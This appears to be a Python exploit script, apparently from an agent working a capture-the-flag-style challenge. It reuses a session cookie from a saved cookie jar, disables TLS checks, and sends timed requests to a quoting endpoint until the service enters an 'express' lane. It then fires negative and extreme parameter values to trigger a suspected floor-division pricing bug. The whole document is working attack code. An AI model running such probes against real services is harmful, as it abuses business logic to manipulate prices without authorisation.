import re, time, json, requests, urllib3
urllib3.disable_warnings()
BASE="https://floor-plan-dabf93cbcbe1.136-85-90-197.sslip.io"
cj=open("/tmp/opencode/fp/cj.txt").read(); m=re.search(r'tariff\s+(\S+)', cj)
s=requests.Session(); s.verify=False; s.cookies.set("tariff", m.group(1))
def me(): return s.get(BASE+"/api/me", timeout=20).json()["tenant"]
def q(a,m):
    try:
        r=s.get(BASE+"/quote/testagent1", params={"a":str(a),"m":str(m)}, timeout=20)
        return r.json()
    except Exception as e: return {"err":str(e)}
def tbl(i): return (40+17*i) % 256
print("current source:",repr(me().get("rule",{}).get("source")),flush=True)
t0=time.time(); n=0; express=False
while time.time()-t0<230:
    q(1, 1)   # warmup: a positive, m small
    n+=1; time.sleep(0.115)
    if n%26==0:
        r=me().get("rule") or {}; lane=r.get("lane")
        print(f"t={time.time()-t0:6.1f} n={n} lane={lane} heat={r.get('heat')}/{r.get('heat_max')}",flush=True)
        if lane=="express":
            express=True
            print("=== EXPRESS PROBES ===",flush=True)
            for a,m in [(1,1),(1,-100),(0,-100),(-1,-100),(-1,100),(-1,-1000),(-1,1000),(-1,-127),(-1,127),(-1,-4000),(-1,4000),(-1,-2048),(-1,2048)]:
                rr=q(a,m); p=rr.get("price")
                # expected if floor bug: index = -a_sign? index = (a//2)*m
                fl = (-1 if a==-1 else (0 if a in (0,1) else None))
                exp_floor = (fl*m) if fl is not None else None
                print(f"  a={a:2} m={m:6} -> {rr}  [floor-index={exp_floor}]",flush=True)
                time.sleep(0.11)
            break
print("DONE lane:",(me().get("rule") or {}).get("lane"),flush=True)
